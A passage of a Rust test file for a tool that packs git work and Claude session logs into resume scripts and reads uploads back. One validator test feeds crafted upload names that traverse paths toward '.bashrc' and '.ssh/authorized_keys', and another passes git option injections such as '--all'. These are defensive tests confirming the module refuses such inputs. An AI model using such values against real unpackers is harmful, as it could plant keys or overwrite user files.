        last["message"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("sandbox")
    );
    assert_ne!(last["uuid"], "u-2");
}

/// A pack made for a clone (`Haves::Commits`, the clone's own commits):
/// `up` gets a large file in its history first, which every clone has.
fn heavy_upstream(root: &Path) -> (PathBuf, PathBuf) {
    let (up, sandbox) = upstream_and_clone(root);
    // Incompressible, so a bundle that carries it is plainly larger.
    let mut big = Vec::new();
    let mut x: u64 = 0x9e37_79b9_7f4a_7c15;
    for _ in 0..(256 * 1024) {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        big.extend_from_slice(&x.to_le_bytes());
    }
    std::fs::write(up.join("photo.bin"), &big).unwrap();
    git(&up, &["add", "-A"]);
    git(&up, &["commit", "-q", "-m", "photo"]);
    git(&sandbox, &["pull", "-q"]);
    (up, sandbox)
}

fn pack_with(root: &Path, dir: &Path, haves: &work_pack::Haves, origin: &str) -> (PathBuf, u64) {
    let bundle = root.join("work.bundle");
    work_pack::snapshot(dir, &bundle, true, haves).unwrap();
    let size = std::fs::metadata(&bundle).unwrap().len();
    let out = root.join("resume.sh");
    work_pack::Pack {
        label: "k3x9ab2q".into(),
        project: "shop".into(),
        origin: Some(origin.into()),
        bundle,
        sessions: vec![],
    }
    .write(&out)
    .unwrap();
    (out, size)
}

/// What a person's clone says it has: `work_pack::HAVES`, run there.
fn haves_of(clone: &Path) -> work_pack::Haves {
    let out = Command::new("sh")
        .args(["-c", work_pack::HAVES])
        .current_dir(clone)
        .output()
        .unwrap();
    assert!(out.status.success());
    work_pack::Haves::Commits(
        String::from_utf8(out.stdout)
            .unwrap()
            .split_whitespace()
            .map(String::from)
            .collect(),
    )
}

#[test]
fn a_pack_for_a_clone_carries_only_what_the_clone_lacks() {
    let root = tmp("thin");
    let (up, sandbox) = heavy_upstream(&root);
    git(&sandbox, &["checkout", "-q", "-b", "fix"]);
    write(&sandbox, "src/fix.rs", "pub fn fix() {}\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "fix"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { half }\n");
    let head = git(&sandbox, &["rev-parse", "HEAD"]);
    let laptop = clone(&root, &up, "laptop");

    let (_, whole) = pack_with(&root, &sandbox, &work_pack::Haves::None, "x");
    let (script, thin) = pack_with(&root, &sandbox, &haves_of(&laptop), up.to_str().unwrap());
    assert!(whole > 2_000_000, "the whole history: {whole} bytes");
    assert!(thin < 4_000, "only the work: {thin} bytes");

    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert_eq!(git(&laptop, &["rev-parse", "HEAD"]), head);
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() { half }\n")
    );
    assert_eq!(
        git(&laptop, &["rev-parse", "refs/remotes/dine-k3x9ab2q/fix"]),
        head
    );
}

#[test]
fn with_no_history_in_common_the_pack_is_whole() {
    let root = tmp("unrelated");
    let (_up, sandbox) = heavy_upstream(&root);
    let other = root.join("other");
    std::fs::create_dir_all(&other).unwrap();
    git(&other, &["init", "-q", "-b", "main"]);
    write(&other, "a", "a\n");
    git(&other, &["add", "-A"]);
    git(&other, &["commit", "-q", "-m", "a"]);

    let whole = bundle_at_a_fixed_time(&sandbox, &work_pack::Haves::None);
    let unshared = bundle_at_a_fixed_time(&sandbox, &haves_of(&other));
    // Commits the sandbox never saw are no use: the same bytes as a whole pack.
    assert!(
        unshared == whole,
        "{} bytes, not {}",
        unshared.len(),
        whole.len()
    );
    // And haves that are not commit ids at all are never passed to git.
    let odd = work_pack::Haves::Commits(vec!["--all".into(), "HEAD".into(), "../x".into()]);
    let odd = bundle_at_a_fixed_time(&sandbox, &odd);
    assert!(odd == whole, "{} bytes, not {}", odd.len(), whole.len());
}

/// The bundle `work_pack::snapshot` makes of all of `dir`'s work, with its
/// work-in-progress commit dated the same each time: dated now, two packs
/// of the same work taken a second apart differ in their compressed bytes.
fn bundle_at_a_fixed_time(dir: &Path, haves: &work_pack::Haves) -> Vec<u8> {
    let out = Command::new("sh")
        .args(["-c", work_pack::SNAPSHOT, "sh"])
        .arg(dir)
        .arg("all")
        .args(haves.args())
        .env("GIT_AUTHOR_DATE", "1700000000 +0000")
        .env("GIT_COMMITTER_DATE", "1700000000 +0000")
        .stdin(std::process::Stdio::null())
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    out.stdout
}

#[test]
fn a_clone_behind_the_remote_fetches_what_the_pack_builds_on() {
    let root = tmp("behind");
    let (up, sandbox) = heavy_upstream(&root);
    // The person cloned before the remote moved on; the sandbox has the new commit.
    let laptop = clone(&root, &up, "laptop");
    write(&up, "CHANGELOG.md", "- later\n");
    git(&up, &["add", "-A"]);
    git(&up, &["commit", "-q", "-m", "later"]);
    git(&sandbox, &["pull", "-q"]);
    git(&sandbox, &["checkout", "-q", "-b", "fix"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { on later }\n");

    // Made with no word from the clone (the app's Download): what the sandbox's remote has is left out.
    let (script, thin) = pack_with(
        &root,
        &sandbox,
        &work_pack::Haves::Remotes,
        up.to_str().unwrap(),
    );
    assert!(thin < 4_000, "{thin} bytes");
    let (ok, out) = resume(&script, &laptop, &root.join("home"), &[]);
    assert!(ok, "{out}");
    assert_eq!(read(&laptop, "CHANGELOG.md").as_deref(), Some("- later\n"));
    assert_eq!(
        read(&laptop, "src/lib.rs").as_deref(),
        Some("pub fn a() { on later }\n")
    );
    // Nothing of the fetch is left in the clone's refs.
    assert!(git(&laptop, &["for-each-ref", "refs/dine"]).is_empty());
}

#[test]
fn a_new_folder_gets_what_the_pack_builds_on_from_the_remote() {
    let root = tmp("thin-fresh");
    let (up, sandbox) = heavy_upstream(&root);
    git(&sandbox, &["checkout", "-q", "-b", "fix"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { fixed }\n");
    let (script, _) = pack_with(
        &root,
        &sandbox,
        &work_pack::Haves::Remotes,
        up.to_str().unwrap(),
    );
    let away = root.join("code");
    std::fs::create_dir_all(&away).unwrap();
    let (ok, out) = resume(&script, &away, &root.join("home"), &[]);
    assert!(ok, "{out}");
    let shop = away.join("shop");
    assert_eq!(
        read(&shop, "src/lib.rs").as_deref(),
        Some("pub fn a() { fixed }\n")
    );
    assert!(shop.join("photo.bin").is_file());
    assert_eq!(
        git(&shop, &["remote", "get-url", "origin"]).trim(),
        up.to_str().unwrap()
    );
}

#[test]
fn a_pack_whose_base_is_nowhere_changes_nothing() {
    let root = tmp("thin-lost");
    let (up, sandbox) = heavy_upstream(&root);
    git(&sandbox, &["checkout", "-q", "-b", "fix"]);
    write(&sandbox, "src/lib.rs", "pub fn a() { fixed }\n");
    let gone = root.join("gone");
    let (script, _) = pack_with(
        &root,
        &sandbox,
        &work_pack::Haves::Remotes,
        gone.to_str().unwrap(),
    );
    let away = root.join("code");
    std::fs::create_dir_all(&away).unwrap();
    let (ok, out) = resume(&script, &away, &root.join("home"), &[]);
    assert!(!ok, "{out}");
    assert!(out.contains("--full"), "{out}");
    assert!(!away.join("shop").exists(), "{out}");
    let _ = up;
}

/// What `curl .../handoff | sh` sends: `<size> <name>\n` and the bytes, in turn.
fn framed(items: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    for (name, body) in items {
        out.extend(format!("{} {name}\n", body.len()).as_bytes());
        out.extend(*body);
    }
    out
}

#[test]
fn an_upload_is_read_into_its_parts() {
    let root = tmp("upload");
    let sid = "1b4e28ba-2fa1-11d2-883f-0016d3cca427";
    let body = framed(&[
        ("folder", b"/home/alice/shop"),
        ("project", b"shop"),
        ("origin", b"https://example.com/alice/shop.git"),
        ("session", sid.as_bytes()),
        ("repo.bundle", b"# v2 git bundle\n"),
        (&format!("claude/{sid}.jsonl"), b"{}\n"),
        (&format!("claude/{sid}/subagents/a.jsonl"), b"{}\n"),
    ]);
    let file = root.join("upload");
    std::fs::write(&file, &body).unwrap();
    let u = work_pack::read_upload(&file, &root.join("parts")).unwrap();
    assert_eq!(u.folder, "/home/alice/shop");
    assert_eq!(u.project, "shop");
    assert_eq!(
        u.origin.as_deref(),
        Some("https://example.com/alice/shop.git")
    );
    assert_eq!(u.session.as_deref(), Some(sid));
    assert_eq!(std::fs::read(&u.bundle).unwrap(), b"# v2 git bundle\n");
    assert_eq!(u.sessions.len(), 2);
    assert_eq!(u.sessions[1].0, format!("{sid}/subagents/a.jsonl"));
}

#[test]
fn an_upload_with_a_strange_part_is_refused() {
    let root = tmp("upload-bad");
    let sid = "1b4e28ba-2fa1-11d2-883f-0016d3cca427";
    let ok: Vec<(&str, &[u8])> = vec![
        ("folder", b"/home/alice/shop"),
        ("project", b"shop"),
        ("repo.bundle", b"x"),
    ];
    let cases: Vec<Vec<(String, Vec<u8>)>> = vec![
        // A path out of the session folder (zip-slip), and other names.
        vec![("claude/../../.bashrc".into(), b"x".to_vec())],
        vec![(format!("claude/{sid}/../../x"), b"x".to_vec())],
        vec![("claude/.ssh/authorized_keys".into(), b"x".to_vec())],
        vec![("../repo.bundle".into(), b"x".to_vec())],
        vec![("hooks".into(), b"x".to_vec())],
        // Twice the same part, and a session id that is not one.
        vec![("project".into(), b"other".to_vec())],
        vec![("session".into(), b"../../x".to_vec())],
        // A folder that is no absolute path.
        vec![("folder".into(), b"relative".to_vec())],
    ];
    for extra in cases {
        let mut items: Vec<(String, Vec<u8>)> = ok
            .iter()
            .map(|(n, b)| (n.to_string(), b.to_vec()))
            .collect();
        items.extend(extra.clone());
        if extra[0].0 == "folder" {
            items.remove(0);
        }
        let refs: Vec<(&str, &[u8])> = items
            .iter()
            .map(|(n, b)| (n.as_str(), b.as_slice()))
            .collect();
        let file = root.join("upload");
        std::fs::write(&file, framed(&refs)).unwrap();
        assert!(
            work_pack::read_upload(&file, &root.join("parts")).is_err(),
            "{extra:?}"
        );
    }
    // Cut short, a size past the end, no bundle.
    for body in [
        b"5 folder\n/ab".to_vec(),
        b"99999999999 repo.bundle\nx".to_vec(),
        framed(&[("folder", b"/x"), ("project", b"shop")]),
    ] {
        let file = root.join("upload");
        std::fs::write(&file, body).unwrap();
        assert!(work_pack::read_upload(&file, &root.join("parts")).is_err());
    }
}

/// What a Mac's tar packs for files with extended attributes (such as
/// `com.apple.provenance`): an AppleDouble `._<name>` entry beside each
/// file. Rewrites the payload of pack `script` to hold one for every file.
fn add_appledouble(script: &Path) {
    let ok = Command::new("sh")
        .arg("-c")
        .arg(
            r#"set -e
skip=$(sed -n 's/^skip=//p' "$1")
d=$(mktemp -d)
head -n $((skip - 1)) "$1" >"$1.new"
tail -n +"$skip" "$1" | tar -xzf - -C "$d"
find "$d" -type f | while IFS= read -r f; do
  printf '\000\005\026\007\000\002\000\000Mac OS X        ' >"$(dirname "$f")/._$(basename "$f")"
done
tar -czf - -C "$d" . >>"$1.new"
mv "$1.new" "$1"
rm -rf "$d""#,
        )
        .arg("sh")
        .arg(script)
        .status()
        .unwrap()
        .success();
    assert!(ok);
}

/// A pack made by a Mac's tar, with AppleDouble `._` files in it, puts
/// only the session's own files in the session folder.
#[test]
fn appledouble_files_in_a_pack_do_not_reach_the_session_folder() {
    let root = tmp("appledouble");
    let (up, sandbox) = sandbox_work(&root);
    let script = pack(
        &root,
        &sandbox,
        vec![
            (format!("{SID}.jsonl"), b"{\"type\":\"user\"}\n".to_vec()),
            (
                format!("{SID}/subagents/agent-a1.jsonl"),
                b"{\"type\":\"user\"}\n".to_vec(),
            ),
        ],
    );
    add_appledouble(&script);
    let laptop = clone(&root, &up, "laptop");
    let home = root.join("home");
    let (ok, out) = resume(&script, &laptop, &home, &[]);
    assert!(ok, "{out}");
    let abs = laptop.canonicalize().unwrap().display().to_string();
    let dir = home
        .join(".claude/projects")
        .join(work_pack::claude_project_dir(&abs).unwrap());
    assert!(dir.join(format!("{SID}.jsonl")).is_file());
    assert!(
        dir.join(format!("{SID}/subagents/agent-a1.jsonl"))
            .is_file()
    );
    let mut found = Vec::new();
    let mut dirs = vec![dir.clone()];
    while let Some(d) = dirs.pop() {
        for e in std::fs::read_dir(&d).unwrap().flatten() {
            if e.file_type().unwrap().is_dir() {
                dirs.push(e.path());
            }
            if e.file_name().to_string_lossy().starts_with('.') {
                found.push(e.path());
            }
        }
    }
    assert!(found.is_empty(), "{found:?}");
}

/// The remote-tracking branches a pack put in a sandbox
/// (`refs/remotes/dine-<label>/`, as after `dine handoff`) are no
/// remote's: a pack of that sandbox for a new folder still carries their
/// commits, which may be ones the person never pushed.
#[test]
fn branches_a_pack_brought_in_are_not_taken_for_a_remotes() {
    let root = tmp("handedoff");
    let sandbox = root.join("sandbox");
    std::fs::create_dir_all(&sandbox).unwrap();
    git(&sandbox, &["init", "-q", "-b", "main"]);
    write(&sandbox, "README.md", "# shop\n");
    git(&sandbox, &["add", "-A"]);
    git(&sandbox, &["commit", "-q", "-m", "never pushed"]);
    git(
        &sandbox,
        &["update-ref", "refs/remotes/dine-handoff/main", "HEAD"],
    );
    write(&sandbox, "draft.txt", "started here\n");
    let nowhere = root.join("no-such-remote.git");
    let (script, _) = pack_with(
        &root,
        &sandbox,
        &work_pack::Haves::Remotes,
        nowhere.to_str().unwrap(),
    );
    let into = root.join("new");
    let (ok, out) = resume(
        &script,
        &root,
        &root.join("home"),
        &["--into", into.to_str().unwrap()],
    );
    assert!(ok, "{out}");
    assert_eq!(read(&into, "draft.txt").as_deref(), Some("started here\n"));
    assert_eq!(
        git(&into, &["log", "-1", "--format=%s"]).trim(),
        "never pushed"
    );
}
